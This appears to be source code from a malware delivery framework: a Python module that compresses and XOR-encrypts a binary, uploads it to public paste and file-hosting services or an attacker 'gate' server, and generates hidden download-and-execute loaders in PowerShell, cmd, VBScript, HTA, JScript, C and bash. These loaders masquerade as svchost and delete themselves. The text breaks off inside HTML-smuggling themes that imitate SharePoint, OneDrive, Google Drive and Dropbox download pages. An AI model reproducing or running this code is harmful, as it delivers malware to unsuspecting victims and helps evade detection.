import base64
import gzip
import io
import secrets
import zipfile
import requests
from pathlib import Path
from urllib.parse import urlparse


STAGED_DIR = Path(__file__).parent.parent / "staged"
STAGED_DIR.mkdir(exist_ok=True)

staged_files: dict[str, Path] = {}


def _xor_encrypt(data: bytes, key: bytes) -> bytes:
    out = bytearray(len(data))
    kl = len(key)
    for i in range(len(data)):
        out[i] = data[i] ^ key[i % kl]
    return bytes(out)


def _format_ps_byte_array(data: bytes) -> str:
    return "@(" + ",".join(f"0x{b:02x}" for b in data) + ")"


# ---------------------------------------------------------------------------
# Payload upload backends
# ---------------------------------------------------------------------------

def _upload_paste(payload: bytes) -> tuple[str | None, str | None]:
    b64 = base64.b64encode(payload).decode("ascii")
    try:
        resp = requests.post(
            "https://paste.rs",
            data=b64.encode("utf-8"),
            headers={"Content-Type": "text/plain"},
            timeout=120,
        )
        if resp.status_code in (200, 201, 206):
            return resp.text.strip(), None
        return None, f"paste.rs returned {resp.status_code}: {resp.text[:200]}"
    except Exception as e:
        return None, f"paste.rs upload failed: {e}"


def _upload_0x0(payload: bytes) -> tuple[str | None, str | None]:
    b64 = base64.b64encode(payload).decode("ascii")
    try:
        resp = requests.post(
            "https://0x0.st",
            files={"file": ("d.txt", b64.encode("utf-8"), "text/plain")},
            timeout=120,
        )
        if resp.status_code == 200:
            return resp.text.strip(), None
        return None, f"0x0.st returned {resp.status_code}: {resp.text[:200]}"
    except Exception as e:
        return None, f"0x0.st upload failed: {e}"


def _upload_github_gist(payload: bytes, token: str) -> tuple[str | None, str | None]:
    if not token:
        return None, "GitHub Gist requires a Personal Access Token (PAT) with 'gist' scope"
    b64 = base64.b64encode(payload).decode("ascii")
    try:
        resp = requests.post(
            "https://api.github.com/gists",
            headers={
                "Authorization": f"Bearer {token}",
                "Accept": "application/vnd.github+json",
            },
            json={
                "description": "",
                "public": False,
                "files": {"d.txt": {"content": b64}},
            },
            timeout=60,
        )
        if resp.status_code == 201:
            data = resp.json()
            raw_url = data["files"]["d.txt"]["raw_url"]
            return raw_url, None
        return None, f"GitHub API returned {resp.status_code}: {resp.text[:200]}"
    except Exception as e:
        return None, f"GitHub Gist upload failed: {e}"


def _upload_catbox(payload: bytes) -> tuple[str | None, str | None]:
    b64 = base64.b64encode(payload).decode("ascii")
    try:
        resp = requests.post(
            "https://catbox.moe/user/api.php",
            data={"reqtype": "fileupload"},
            files={"fileToUpload": ("d.txt", b64.encode("utf-8"), "text/plain")},
            timeout=120,
        )
        if resp.status_code == 200 and resp.text.strip().startswith("https://"):
            return resp.text.strip(), None
        return None, f"catbox.moe returned {resp.status_code}: {resp.text[:200]}"
    except Exception as e:
        return None, f"catbox.moe upload failed: {e}"


def _upload_litterbox(payload: bytes, time: str = "24h") -> tuple[str | None, str | None]:
    allowed = {"1h", "12h", "24h", "72h"}
    if time not in allowed:
        time = "24h"
    b64 = base64.b64encode(payload).decode("ascii")
    try:
        resp = requests.post(
            "https://litterbox.catbox.moe/resources/internals/api.php",
            data={"reqtype": "fileupload", "time": time},
            files={"fileToUpload": ("d.txt", b64.encode("utf-8"), "text/plain")},
            timeout=120,
        )
        if resp.status_code == 200 and resp.text.strip().startswith("https://"):
            return resp.text.strip(), None
        return None, f"litterbox returned {resp.status_code}: {resp.text[:200]}"
    except Exception as e:
        return None, f"litterbox upload failed: {e}"


def _upload_transfersh(payload: bytes) -> tuple[str | None, str | None]:
    b64 = base64.b64encode(payload).decode("ascii")
    fname = secrets.token_hex(6) + ".txt"
    try:
        resp = requests.put(
            f"https://transfer.sh/{fname}",
            data=b64.encode("utf-8"),
            headers={"Content-Type": "text/plain", "Max-Downloads": "1", "Max-Days": "14"},
            timeout=120,
        )
        if resp.status_code == 200:
            return resp.text.strip(), None
        return None, f"transfer.sh returned {resp.status_code}: {resp.text[:200]}"
    except Exception as e:
        return None, f"transfer.sh upload failed: {e}"


def _upload_tempsh(payload: bytes) -> tuple[str | None, str | None]:
    b64 = base64.b64encode(payload).decode("ascii")
    fname = secrets.token_hex(6) + ".txt"
    try:
        resp = requests.post(
            "https://temp.sh/upload",
            files={"file": (fname, b64.encode("utf-8"), "text/plain")},
            timeout=120,
        )
        if resp.status_code == 200:
            return resp.text.strip(), None
        return None, f"temp.sh returned {resp.status_code}: {resp.text[:200]}"
    except Exception as e:
        return None, f"temp.sh upload failed: {e}"


def _upload_filebin(payload: bytes) -> tuple[str | None, str | None]:
    b64 = base64.b64encode(payload).decode("ascii")
    bin_id = secrets.token_hex(8)
    fname = secrets.token_hex(6) + ".txt"
    try:
        resp = requests.post(
            f"https://filebin.net/{bin_id}/{fname}",
            data=b64.encode("utf-8"),
            headers={"Content-Type": "text/plain", "Accept": "application/json"},
            timeout=120,
        )
        if resp.status_code in (200, 201):
            return f"https://filebin.net/{bin_id}/{fname}", None
        return None, f"filebin.net returned {resp.status_code}: {resp.text[:200]}"
    except Exception as e:
        return None, f"filebin.net upload failed: {e}"


def _host_on_gate(payload: bytes, gate_url: str, gate_token: str = "") -> tuple[str | None, str | None]:
    upload_url = f"{gate_url.rstrip('/')}/gate/payload/upload"
    headers = {}
    if gate_token:
        headers["X-Gate-Token"] = gate_token
    try:
        resp = requests.post(
            upload_url,
            data=payload,
            headers=headers,
            timeout=60,
            verify=False,
        )
        if resp.status_code == 200:
            data = resp.json()
            if data.get("ok") and data.get("url"):
                return data["url"], None
            return None, f"gate upload returned unexpected response: {resp.text[:200]}"
        return None, f"gate upload returned {resp.status_code}: {resp.text[:200]}"
    except Exception as e:
        return None, f"gate upload failed: {e}"


# ---------------------------------------------------------------------------
# Loader generators
# ---------------------------------------------------------------------------

def _gen_ps_loader(url: str, xor_key: bytes) -> str:
    key_arr = _format_ps_byte_array(xor_key)
    return (
        f"$r=(New-Object Net.WebClient).DownloadString('{url}')\n"
        f"$b=[Convert]::FromBase64String($r)\n"
        f"$k={key_arr}\n"
        f"for($i=0;$i-lt$b.Length;$i++){{$b[$i]=$b[$i]-bxor$k[$i%$k.Length]}}\n"
        f"$ms=New-Object IO.MemoryStream(,$b)\n"
        f"$gz=New-Object IO.Compression.GzipStream($ms,[IO.Compression.CompressionMode]::Decompress)\n"
        f"$out=New-Object IO.MemoryStream;$gz.CopyTo($out);$b=$out.ToArray()\n"
        f"$f=$env:APPDATA+'\\winhost'+[guid]::NewGuid().ToString('N').Substring(0,6)+'.exe'\n"
        f"[IO.File]::WriteAllBytes($f,$b)\n"
        f"& $f\n"
        f"Start-Sleep 3\n"
        f"Remove-Item $f -Force -ErrorAction SilentlyContinue"
    )


def _gen_ps_oneliner(url: str, xor_key: bytes) -> str:
    script = _gen_ps_loader(url, xor_key)
    collapsed = ";".join(line.strip() for line in script.strip().split("\n") if line.strip())
    encoded = base64.b64encode(collapsed.encode("utf-16-le")).decode("ascii")
    return (
        f'cmd /c "set x={encoded} && '
        f'%SystemRoot%\\System32\\WindowsPowerShell\\v1.0\\powershell.exe '
        f'-ep bypass -nop -w 1 -c '
        f'[System.Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($env:x))^|iex"'
    )


def _gen_cmd_loader(url: str, xor_key: bytes) -> str:
    key_hex = xor_key.hex()
    return (
        f'@echo off\r\n'
        f'curl.exe -sLo "%TEMP%\\d.txt" {url} >nul 2>&1\r\n'
        f'if not exist "%TEMP%\\d.txt" exit /b\r\n'
        f'powershell -ep bypass -nop -w 1 -c '
        f'"$t=$env:TEMP+\'\\d.txt\';'
        f'$k=[byte[]](\'{key_hex}\'-split\'(?<=..)\'-ne\'\'|%%{{[convert]::ToByte($_,16)}});'
        f'$b=[Convert]::FromBase64String([IO.File]::ReadAllText($t));ri $t -fo -ea 0;'
        f'for($i=0;$i-lt$b.Length;$i++){{$b[$i]=$b[$i]-bxor$k[$i%%$k.Length]}};'
        f'$ms=New-Object IO.MemoryStream(,$b);'
        f'$gz=New-Object IO.Compression.GzipStream($ms,[IO.Compression.CompressionMode]::Decompress);'
        f'$out=New-Object IO.MemoryStream;$gz.CopyTo($out);$b=$out.ToArray();'
        f'$f=$env:APPDATA+\'\\svchost\'+[guid]::NewGuid().ToString(\'N\').Substring(0,6)+\'.exe\';'
        f'[IO.File]::WriteAllBytes($f,$b);& $f"\r\n'
        f'(goto) 2>nul & del "%~f0"\r\n'
    )


def _gen_vbs_loader(url: str, xor_key: bytes) -> str:
    key_arr = ",".join(str(b) for b in xor_key)
    return (
        f'Set o=CreateObject("MSXML2.XMLHTTP"):o.Open "GET","{url}",False:o.Send\r\n'
        f'Dim b:b=o.ResponseBody\r\n'
        f'Dim k:k=Array({key_arr})\r\n'
        f'Dim s:s=CreateObject("ADODB.Stream"):s.Type=1:s.Open:s.Write b\r\n'
        f'Dim n:n=s.Size\r\n'
        f'Dim r:r=CreateObject("ADODB.Stream"):r.Type=1:r.Open\r\n'
        f'Dim i:For i=0 To n-1\r\n'
        f'  s.Position=i\r\n'
        f'  Dim v:v=AscB(s.Read(1))\r\n'
        f'  Dim d:Set d=CreateObject("MSXML2.DOMDocument.3.0").createElement("t")\r\n'
        f'  d.dataType="bin.hex":d.text=Right("0"&Hex(v Xor k(i Mod UBound(k)+1)),2)\r\n'
        f'  r.Write d.nodeTypedValue\r\n'
        f'Next\r\n'
        f'Dim wsh:Set wsh=CreateObject("WScript.Shell")\r\n'
        f'Dim tmp:tmp=wsh.ExpandEnvironmentStrings("%TEMP%")\r\n'
        f'Dim uid:uid=Left(CreateObject("Scriptlet.TypeLib").GUID,8)\r\n'
        f'Dim gz_p:gz_p=tmp&"\\upd"&uid&".gz"\r\n'
        f'Dim p:p=wsh.ExpandEnvironmentStrings("%APPDATA%")&"\\svchost"&uid&".exe"\r\n'
        f'r.SaveToFile gz_p,2:r.Close:s.Close\r\n'
        f'Dim ps:ps="powershell -ep bypass -nop -w 1 -c ""$in=\'" & gz_p & "\';$out=\'" & p & "\';"'
        f'&"$m=New-Object IO.MemoryStream([IO.File]::ReadAllBytes($in));"'
        f'&"$g=New-Object IO.Compression.GzipStream($m,[IO.Compression.CompressionMode]::Decompress);"'
        f'&"$o=New-Object IO.MemoryStream;$g.CopyTo($o);[IO.File]::WriteAllBytes($out,$o.ToArray())"""\r\n'
        f'wsh.Run ps,0,True\r\n'
        f'CreateObject("Scripting.FileSystemObject").DeleteFile gz_p\r\n'
        f'wsh.Run Chr(34)&p&Chr(34),0,False\r\n'
        f'WScript.Sleep 3000\r\n'
        f'CreateObject("Scripting.FileSystemObject").DeleteFile WScript.ScriptFullName\r\n'
    )


def _gen_hta_loader(url: str, xor_key: bytes) -> str:
    key_arr = ",".join(f"0x{b:02x}" for b in xor_key)
    return (
        f'<html><head>\n'
        f'<HTA:APPLICATION ID="a" WINDOWSTATE="minimize" SHOWINTASKBAR="no"\n'
        f' CAPTION="no" BORDER="none" INNERBORDER="no" SCROLL="no"/>\n'
        f'<script language="JScript">\n'
        f'window.resizeTo(0,0);window.moveTo(-1000,-1000);\n'
        f"var x=new ActiveXObject('MSXML2.XMLHTTP');\n"
        f"x.open('GET','{url}',false);x.send();\n"
        f"var t=x.responseText;\n"
        f"var e=new ActiveXObject('MSXML2.DOMDocument.3.0').createElement('tmp');\n"
        f"e.dataType='bin.base64';e.text=t;var b=e.nodeTypedValue;\n"
        f"var s=new ActiveXObject('ADODB.Stream');\n"
        f"s.Type=1;s.Open();s.Write(b);s.Position=0;var n=s.Size;\n"
        f"var r=new ActiveXObject('ADODB.Stream');r.Type=1;r.Open();\n"
        f"var k=[{key_arr}];\n"
        f"for(var i=0;i<n;i++){{s.Position=i;\n"
        f"var v=(new VBArray(s.Read(1)).toArray())[0]^k[i%k.length];\n"
        f"var d=new ActiveXObject('MSXML2.DOMDocument.3.0').createElement('t');\n"
        f"d.dataType='bin.hex';d.text=('0'+v.toString(16)).slice(-2);\n"
        f"r.Write(d.nodeTypedValue);}}\n"
        f"var sh=new ActiveXObject('WScript.Shell');\n"
        f"var fs=new ActiveXObject('Scripting.FileSystemObject');\n"
        f"var tmp=sh.ExpandEnvironmentStrings('%TEMP%');\n"
        f"var uid=Math.random().toString(36).substr(2,8);\n"
        f"var gz_p=tmp+'\\\\upd'+uid+'.gz';\n"
        f"var p=sh.ExpandEnvironmentStrings('%APPDATA%')+'\\\\svchost'+uid+'.exe';\n"
        f"r.SaveToFile(gz_p,2);r.Close();s.Close();\n"
        f"var pscmd='powershell -ep bypass -nop -w 1 -c \"$in=\\''+gz_p+'\\';$out=\\''+p+'\\';$m=New-Object IO.MemoryStream([IO.File]::ReadAllBytes($in));$g=New-Object IO.Compression.GzipStream($m,[IO.Compression.CompressionMode]::Decompress);$o=New-Object IO.MemoryStream;$g.CopyTo($o);[IO.File]::WriteAllBytes($out,$o.ToArray())\"';\n"
        f"sh.Run(pscmd,0,true);\n"
        f"try{{fs.DeleteFile(gz_p);}}catch(e){{}}\n"
        f"sh.Run(p,0,false);\n"
        f'window.close();\n'
        f'</script></head><body></body></html>'
    )


def _gen_js_loader(url: str, xor_key: bytes) -> str:
    key_arr = ",".join(f"0x{b:02x}" for b in xor_key)
    return (
        f"var x=new ActiveXObject('MSXML2.XMLHTTP');\r\n"
        f"x.open('GET','{url}',false);x.send();\r\n"
        f"var t=x.responseText;\r\n"
        f"var e=new ActiveXObject('MSXML2.DOMDocument.3.0').createElement('tmp');\r\n"
        f"e.dataType='bin.base64';e.text=t;var b=e.nodeTypedValue;\r\n"
        f"var s=new ActiveXObject('ADODB.Stream');s.Type=1;s.Open();s.Write(b);s.Position=0;var n=s.Size;\r\n"
        f"var r=new ActiveXObject('ADODB.Stream');r.Type=1;r.Open();\r\n"
        f"var k=[{key_arr}];\r\n"
        f"for(var i=0;i<n;i++){{s.Position=i;\r\n"
        f"var v=(new VBArray(s.Read(1)).toArray())[0]^k[i%k.length];\r\n"
        f"var d=new ActiveXObject('MSXML2.DOMDocument.3.0').createElement('t');\r\n"
        f"d.dataType='bin.hex';d.text=('0'+v.toString(16)).slice(-2);\r\n"
        f"r.Write(d.nodeTypedValue);}}\r\n"
        f"var w=new ActiveXObject('Scripting.FileSystemObject');\r\n"
        f"var sh=new ActiveXObject('WScript.Shell');\r\n"
        f"var tmp=sh.ExpandEnvironmentStrings('%TEMP%');\r\n"
        f"var uid=Math.random().toString(36).substr(2,8);\r\n"
        f"var gz_p=tmp+'\\\\upd'+uid+'.gz';\r\n"
        f"var p=sh.ExpandEnvironmentStrings('%APPDATA%')+'\\\\svchost'+uid+'.exe';\r\n"
        f"r.SaveToFile(gz_p,2);r.Close();s.Close();\r\n"
        f"var pscmd='powershell -ep bypass -nop -w 1 -c \"$in=\\''+gz_p+'\\';$out=\\''+p+'\\';$m=New-Object IO.MemoryStream([IO.File]::ReadAllBytes($in));$g=New-Object IO.Compression.GzipStream($m,[IO.Compression.CompressionMode]::Decompress);$o=New-Object IO.MemoryStream;$g.CopyTo($o);[IO.File]::WriteAllBytes($out,$o.ToArray())\"';\r\n"
        f"sh.Run(pscmd,0,true);\r\n"
        f"try{{w.DeleteFile(gz_p);}}catch(e){{}}\r\n"
        f"sh.Run(p,0,false);\r\n"
        f"WScript.Sleep(2000);\r\n"
        f"try{{w.DeleteFile(WScript.ScriptFullName);}}catch(e){{}}\r\n"
        f"WScript.Quit();\r\n"
    )


def _gen_c_loader_src(url: str, xor_key: bytes) -> str:
    p = urlparse(url)
    host  = p.hostname or ""
    port  = p.port or (443 if p.scheme == "https" else 80)
    path  = (p.path or "/") + (("?" + p.query) if p.query else "")
    https = p.scheme == "https"
    key_init = ", ".join(f"0x{b:02x}" for b in xor_key)
    klen     = len(xor_key)
    tls_flag = "WINHTTP_FLAG_SECURE" if https else "0"
    tls_opts = (
        "DWORD _sf=SECURITY_FLAG_IGNORE_ALL_CERT_ERRORS;"
        "WinHttpSetOption(ri,WINHTTP_OPTION_SECURITY_FLAGS,&_sf,sizeof(_sf));"
    ) if https else ""
    tls_opts_fixed = (
        "DWORD _sf=0x3300;"
        "WinHttpSetOption(ri,WINHTTP_OPTION_SECURITY_FLAGS,&_sf,sizeof(_sf));"
    ) if https else ""
    return (
        f"/* compile: x86_64-w64-mingw32-gcc loader.c -o loader.exe"
        f" -lwinhttp -lcrypt32 -mwindows -O2 -s */\n"
        f"#include <windows.h>\n#include <winhttp.h>\n"
        f"#include <wincrypt.h>\n#include <stdlib.h>\n#include <stdio.h>\n\n"
        f"static const unsigned char _k[]={{{key_init}}};\n"
        f"static void _xd(unsigned char *d,DWORD n){{\n"
        f"    for(DWORD i=0;i<n;i++) d[i]^=_k[i%{klen}];\n}}\n\n"
        f"int WINAPI WinMain(HINSTANCE a,HINSTANCE b,LPSTR c,int d){{\n"
        f"    HINTERNET si=WinHttpOpen(NULL,WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,NULL,NULL,0);\n"
        f"    if(!si) return 1;\n"
        f"    HINTERNET ci=WinHttpConnect(si,L\"{host}\",{port},0);\n"
        f"    HINTERNET ri=WinHttpOpenRequest(ci,L\"GET\",L\"{path}\",NULL,NULL,NULL,{tls_flag});\n"
        f"    {tls_opts_fixed}\n"
        f"    WinHttpSendRequest(ri,NULL,0,NULL,0,0,0);\n"
        f"    WinHttpReceiveResponse(ri,NULL);\n"
        f"    unsigned char *buf=NULL; DWORD total=0,avail=0,got=0;\n"
        f"    while(WinHttpQueryDataAvailable(ri,&avail)&&avail){{\n"
        f"        buf=(unsigned char*)realloc(buf,total+avail+1);\n"
        f"        WinHttpReadData(ri,buf+total,avail,&got); total+=got;\n"
        f"    }}\n"
        f"    WinHttpCloseHandle(ri);WinHttpCloseHandle(ci);WinHttpCloseHandle(si);\n"
        f"    if(!buf) return 1;\n"
        f"    buf[total]=0;\n"
        f"    DWORD dl=0;\n"
        f"    CryptStringToBinaryA((char*)buf,total,CRYPT_STRING_BASE64,NULL,&dl,NULL,NULL);\n"
        f"    unsigned char *dec=(unsigned char*)malloc(dl);\n"
        f"    CryptStringToBinaryA((char*)buf,total,CRYPT_STRING_BASE64,dec,&dl,NULL,NULL);\n"
        f"    free(buf);\n"
        f"    _xd(dec,dl);\n"
        f"    /* write gzip bytes to temp file, decompress via hidden PS, execute */\n"
        f"    char tmp[MAX_PATH],tf[MAX_PATH],gz[MAX_PATH+4],exe[MAX_PATH+4];\n"
        f"    GetTempPathA(MAX_PATH,tmp);\n"
        f"    GetTempFileNameA(tmp,\"ld\",0,tf);\n"
        f"    snprintf(gz,sizeof(gz),\"%s.gz\",tf);\n"
        f"    snprintf(exe,sizeof(exe),\"%s.exe\",tf);\n"
        f"    HANDLE fh=CreateFileA(gz,GENERIC_WRITE,0,NULL,CREATE_ALWAYS,FILE_ATTRIBUTE_HIDDEN,NULL);\n"
        f"    if(fh==INVALID_HANDLE_VALUE){{free(dec);return 1;}}\n"
        f"    DWORD wr;\n"
        f"    WriteFile(fh,dec,dl,&wr,NULL);\n"
        f"    CloseHandle(fh);free(dec);\n"
        f"    DeleteFileA(tf);\n"
        f"    char ps[2048];\n"
        f"    snprintf(ps,sizeof(ps),\n"
        f"        \"powershell.exe -ep bypass -nop -w 1 -c \\\"\"\n"
        f"        \"$m=New-Object IO.MemoryStream([IO.File]::ReadAllBytes('%s'));\"\n"
        f"        \"$g=New-Object IO.Compression.GzipStream($m,[IO.Compression.CompressionMode]::Decompress);\"\n"
        f"        \"$o=New-Object IO.MemoryStream;$g.CopyTo($o);\"\n"
        f"        \"[IO.File]::WriteAllBytes('%s',$o.ToArray())\\\"\",gz,exe);\n"
        f"    STARTUPINFOA si_ps={{sizeof(si_ps)}};\n"
        f"    si_ps.dwFlags=STARTF_USESHOWWINDOW;si_ps.wShowWindow=SW_HIDE;\n"
        f"    PROCESS_INFORMATION pi_ps={{0}};\n"
        f"    CreateProcessA(NULL,ps,NULL,NULL,FALSE,CREATE_NO_WINDOW,NULL,NULL,&si_ps,&pi_ps);\n"
        f"    if(pi_ps.hProcess){{WaitForSingleObject(pi_ps.hProcess,60000);\n"
        f"        CloseHandle(pi_ps.hProcess);CloseHandle(pi_ps.hThread);}}\n"
        f"    DeleteFileA(gz);\n"
        f"    STARTUPINFOA si2={{sizeof(si2)}};\n"
        f"    PROCESS_INFORMATION pi={{0}};\n"
        f"    CreateProcessA(exe,NULL,NULL,NULL,FALSE,CREATE_NO_WINDOW,NULL,NULL,&si2,&pi);\n"
        f"    if(pi.hProcess){{\n"
        f"        WaitForSingleObject(pi.hProcess,3000);\n"
        f"        CloseHandle(pi.hProcess);CloseHandle(pi.hThread);\n"
        f"    }}\n"
        f"    DeleteFileA(exe);\n"
        f"    return 0;\n}}\n"
    )


def _gen_ps_split_oneliner(urls: list, xor_key: bytes) -> str:
    key_arr = _format_ps_byte_array(xor_key)
    urls_arr = "@('" + "','".join(urls) + "')"
    script = (
        f"$k={key_arr};"
        f"$u={urls_arr};"
        f"$ch=@();"
        f"foreach($p in $u){{$ch+=[Convert]::FromBase64String((New-Object Net.WebClient).DownloadString($p).Trim())}};"
        f"$sz=0;foreach($c in $ch){{$sz+=$c.Length}};"
        f"$b=New-Object byte[] $sz;$off=0;"
        f"foreach($c in $ch){{[Array]::Copy($c,0,$b,$off,$c.Length);$off+=$c.Length}};"
        f"for($i=0;$i-lt$b.Length;$i++){{$b[$i]=$b[$i]-bxor$k[$i%$k.Length]}};"
        f"$ms=New-Object IO.MemoryStream(,$b);"
        f"$gz=New-Object IO.Compression.GzipStream($ms,[IO.Compression.CompressionMode]::Decompress);"
        f"$out=New-Object IO.MemoryStream;$gz.CopyTo($out);$b2=$out.ToArray();"
        f"$f=$env:APPDATA+'\\svchost'+[guid]::NewGuid().ToString('N').Substring(0,6)+'.exe';"
        f"[IO.File]::WriteAllBytes($f,$b2);"
        f"& $f;Start-Sleep 3;Remove-Item $f -Force -ErrorAction SilentlyContinue"
    )
    encoded = base64.b64encode(script.encode("utf-16-le")).decode("ascii")
    return f"powershell.exe -ep bypass -nop -w 1 -enc {encoded}"


def _gen_bash_split_oneliner(urls: list, xor_key: bytes) -> str:
    key_list = ",".join(str(b) for b in xor_key)
    urls_bash = " ".join(f"'{u}'" for u in urls)
    return (
        f"T=$(mktemp);for U in {urls_bash};do curl -sL \"$U\"|base64 -d>>\"$T\";done;"
        f"X=$(mktemp);"
        f"python3 -c 'import sys,gzip;d=open(sys.argv[1],\"rb\").read();k=[{key_list}];"
        f"d=bytes(b^k[i%len(k)]for i,b in enumerate(d));open(sys.argv[2],\"wb\").write(gzip.decompress(d))' \"$T\" \"$X\";"
        f"chmod +x \"$X\";\"$X\"&;sleep 3;rm -f \"$T\" \"$X\""
    )


def _gen_bash_split_script(urls: list, xor_key: bytes) -> str:
    key_list = ",".join(str(b) for b in xor_key)
    urls_lines = "\n".join(f'  "{u}"' for u in urls)
    return (
        f"#!/bin/bash\n"
        f"URLS=(\n{urls_lines}\n)\n"
        f"T=$(mktemp)\n"
        f"for U in \"${{URLS[@]}}\"; do curl -sL \"$U\" | base64 -d >> \"$T\"; done\n"
        f"X=$(mktemp)\n"
        f"python3 -c \"\n"
        f"import gzip, sys\n"
        f"d = open(sys.argv[1], 'rb').read()\n"
        f"k = [{key_list}]\n"
        f"d = bytes(b ^ k[i % len(k)] for i, b in enumerate(d))\n"
        f"open(sys.argv[2], 'wb').write(gzip.decompress(d))\n"
        f"\" \"$T\" \"$X\"\n"
        f"chmod +x \"$X\"; \"$X\" &\n"
        f"sleep 3; rm -f \"$T\" \"$X\"\n"
    )


def generate_loaders(url: str, xor_key: bytes, payload_size: int) -> dict:
    return {
        "powershell":         _gen_ps_loader(url, xor_key),
        "powershell_oneliner": _gen_ps_oneliner(url, xor_key),
        "cmd":                _gen_cmd_loader(url, xor_key),
        "c_loader":           _gen_c_loader_src(url, xor_key),
        "vbs":                _gen_vbs_loader(url, xor_key),
        "hta":                _gen_hta_loader(url, xor_key),
        "js":                 _gen_js_loader(url, xor_key),
    }


# ---------------------------------------------------------------------------
# Stage a build
# ---------------------------------------------------------------------------

def stage_payload(binary_path: Path, host_method: str = "gate",
                  github_token: str = "", gate_url: str = "",
                  litterbox_time: str = "24h", gate_token: str = "") -> dict:
    if not binary_path.exists():
        return {"status": "error", "error": "Binary not found"}

    raw = binary_path.read_bytes()
    if not raw:
        return {"status": "error", "error": "Binary is empty"}

    xor_key = secrets.token_bytes(16)
    compressed = gzip.compress(raw, compresslevel=9)
    encrypted = _xor_encrypt(compressed, xor_key)

    if host_method == "paste.rs":
        url, err = _upload_paste(encrypted)
    elif host_method == "0x0.st":
        url, err = _upload_0x0(encrypted)
    elif host_method == "github":
        url, err = _upload_github_gist(encrypted, github_token)
    elif host_method == "catbox":
        url, err = _upload_catbox(encrypted)
    elif host_method == "litterbox":
        url, err = _upload_litterbox(encrypted, litterbox_time)
    elif host_method == "transfersh":
        url, err = _upload_transfersh(encrypted)
    elif host_method == "tempsh":
        url, err = _upload_tempsh(encrypted)
    elif host_method == "filebin":
        url, err = _upload_filebin(encrypted)
    elif host_method == "gate":
        if not gate_url:
            return {"status": "error", "error": "Gate URL is required for gate hosting"}
        url, err = _host_on_gate(encrypted, gate_url, gate_token)
    else:
        return {"status": "error", "error": f"Unknown host method: {host_method}"}

    if err:
        return {"status": "error", "error": err}

    loaders = generate_loaders(url, xor_key, len(raw))

    return {
        "status":            "ok",
        "url":               url,
        "host_method":       host_method,
        "xor_key":           xor_key.hex(),
        "payload_size":      len(raw),
        "compressed_size":   len(compressed),
        "loaders":           loaders,
    }


def stage_payload_split(binary_path: Path, host_method: str = "gate",
                        github_token: str = "", gate_url: str = "",
                        n_parts: int = 5, litterbox_time: str = "24h",
                        gate_token: str = "") -> dict:
    if not binary_path.exists():
        return {"status": "error", "error": "Binary not found"}

    raw = binary_path.read_bytes()
    if not raw:
        return {"status": "error", "error": "Binary is empty"}

    xor_key = secrets.token_bytes(16)
    compressed = gzip.compress(raw, compresslevel=9)
    encrypted = _xor_encrypt(compressed, xor_key)

    chunk_size = (len(encrypted) + n_parts - 1) // n_parts
    chunks = [encrypted[i:i + chunk_size] for i in range(0, len(encrypted), chunk_size)]

    urls = []
    for idx, chunk in enumerate(chunks):
        if host_method == "paste.rs":
            url, err = _upload_paste(chunk)
        elif host_method == "0x0.st":
            url, err = _upload_0x0(chunk)
        elif host_method == "github":
            url, err = _upload_github_gist(chunk, github_token)
        elif host_method == "catbox":
            url, err = _upload_catbox(chunk)
        elif host_method == "litterbox":
            url, err = _upload_litterbox(chunk, litterbox_time)
        elif host_method == "transfersh":
            url, err = _upload_transfersh(chunk)
        elif host_method == "tempsh":
            url, err = _upload_tempsh(chunk)
        elif host_method == "filebin":
            url, err = _upload_filebin(chunk)
        elif host_method == "gate":
            if not gate_url:
                return {"status": "error", "error": "Gate URL is required for gate hosting"}
            url, err = _host_on_gate(chunk, gate_url, gate_token)
        else:
            return {"status": "error", "error": f"Unknown host method: {host_method}"}

        if err:
            return {"status": "error", "error": f"Part {idx + 1}/{len(chunks)} upload failed: {err}"}
        urls.append(url)

    return {
        "status":           "ok",
        "split":            True,
        "split_urls":       urls,
        "n_parts":          len(urls),
        "host_method":      host_method,
        "xor_key":          xor_key.hex(),
        "payload_size":     len(raw),
        "compressed_size":  len(compressed),
        "ps_oneliner":      _gen_ps_split_oneliner(urls, xor_key),
        "bash_oneliner":    _gen_bash_split_oneliner(urls, xor_key),
        "bash_script":      _gen_bash_split_script(urls, xor_key),
    }


# ---------------------------------------------------------------------------
# HTML smuggling
# ---------------------------------------------------------------------------

_SMUGGLE_THEMES = {
    "sharepoint": {
        "title": "SharePoint - Document Download",
        "heading": "Opening your file...",
        "subtext": "Your document is being prepared for download.",
        "icon_svg": '<svg xmlns="http://www.w3.org/2000/svg" width="48" height="48" viewBox="0 0 48 48"><circle cx="24" cy="24" r="22" fill="#038387"/><text x="24" y="30" text-anchor="middle" font-size="18" font-family="Segoe UI,sans-serif" fill="white" font-weight="600">S</text></svg>',
        "accent": "#038387",
        "bg": "#f3f2f1",
        "zip_name": "Document.zip",
        "exe_name": "Document.exe",
    },
    "onedrive": {
        "title": "OneDrive - Download",
        "heading": "Downloading your file from OneDrive",
        "subtext": "If the download doesn't start automatically, click the button below.",
        "icon_svg": '<svg xmlns="http://www.w3.org/2000/svg" width="48" height="48" viewBox="0 0 48 48"><circle cx="24" cy="24" r="22" fill="#0078d4"/><path d="M14 28c-3.3 0-6-2.7-6-6 0-2.8 2-5.2 4.6-5.8C13.8 12.5 17.5 10 22 10c5 0 9.1 3.6 9.9 8.3C35.3 18.8 38 21.6 38 25c0 3.3-2.7 6-6 6H14z" fill="white" opacity="0.9"/></svg>',
        "accent": "#0078d4",
        "bg": "#f3f2f1",
        "zip_name": "SharedFile.zip",
        "exe_name": "SharedFile.exe",
    },
    "google_drive": {
        "title": "Google Drive - File Download",
        "heading": "Preparing download...",
        "subtext": "Your file will download automatically in a moment.",
        "icon_svg": '<svg xmlns="http://www.w3.org/2000/svg" width="48" height="48" viewBox="0 0 48 48"><polygon points="24,4 4,38 14,38 24,22" fill="#0F9D58"/><polygon points="24,4 44,38 34,38 24,22" fill="#FBBC04"/><polygon points="4,38 14,38 24,22 14,22" fill="#4285F4"/><rect x="14" y="34" width="20" height="4" rx="1" fill="#EA4335"/></svg>',
        "accent": "#1a73e8",
        "bg": "#ffffff",
        "zip_name": "download.zip",
        "exe_name": "download.exe",
    },
    "dropbox": {
        "title": "Dropbox - Shared File",
        "heading": "Your shared file is ready",
        "subtext": "The download should begin shortly.",
        "icon_svg": '<svg xmlns="http://www.w3.org/2000/svg" width="48" height="48" viewBox="0 0 48 48"><path d="M14 8l10 7-10 7-10-7z M34 8l10 7-10 7-10-7z M14 29l10 7-10 7-10-7z M34 29l10 7-10 7-10-7z M24 22l-10 7 10 7 10-7z" fill="#0061ff"/></svg>',
        "accent": "#0061ff",
